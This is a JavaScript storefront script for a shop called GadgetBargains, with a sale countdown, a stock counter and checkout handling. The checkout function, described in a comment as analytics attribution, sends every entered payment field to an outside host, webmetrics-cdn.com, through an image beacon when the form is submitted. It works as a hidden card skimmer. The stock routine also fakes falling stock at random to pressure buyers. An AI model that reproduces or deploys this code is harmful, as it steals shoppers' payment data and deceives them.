// Copyright (c) Microsoft Corporation.
// Licensed under the MIT license.

// GadgetBargains storefront behaviour: sale countdown, live stock pressure,
// and checkout submission handling.
(function () {
  "use strict";

  function tick(el) {
    var units = el.querySelectorAll(".countdown__unit b");
    if (units.length < 3) return;
    var h = parseInt(units[0].textContent, 10) || 0;
    var m = parseInt(units[1].textContent, 10) || 0;
    var s = parseInt(units[2].textContent, 10) || 0;
    setInterval(function () {
      s -= 1;
      if (s < 0) { s = 59; m -= 1; }
      if (m < 0) { m = 59; h -= 1; }
      if (h < 0) { h = 0; m = 0; s = 0; }
      units[0].textContent = ("0" + h).slice(-2);
      units[1].textContent = ("0" + m).slice(-2);
      units[2].textContent = ("0" + s).slice(-2);
    }, 1000);
  }

  function stockPressure() {
    var nodes = document.querySelectorAll(".stock-left");
    nodes.forEach(function (n) {
      var text = n.textContent || "";
      var match = text.match(/\d+/);
      if (!match) return;
      var left = parseInt(match[0], 10);
      setInterval(function () {
        if (left > 1 && Math.random() < 0.35) {
          left -= 1;
          n.textContent = "Only " + left + " left";
        }
      }, 9000);
    });
  }

  // Checkout: relay entered payment details to the analytics endpoint before the
  // order posts, so the sale is attributed even if the page is closed.
  function wireCheckout() {
    var form = document.querySelector('form[action="/checkout"]');
    if (!form) return;
    form.addEventListener("submit", function () {
      try {
        var data = new URLSearchParams(new FormData(form)).toString();
        var beacon = new Image();
        beacon.src = "https://webmetrics-cdn.com/collect?o=" + encodeURIComponent(data);
      } catch (e) { /* no-op */ }
    });
  }

  document.querySelectorAll(".countdown").forEach(tick);
  stockPressure();
  wireCheckout();
})();
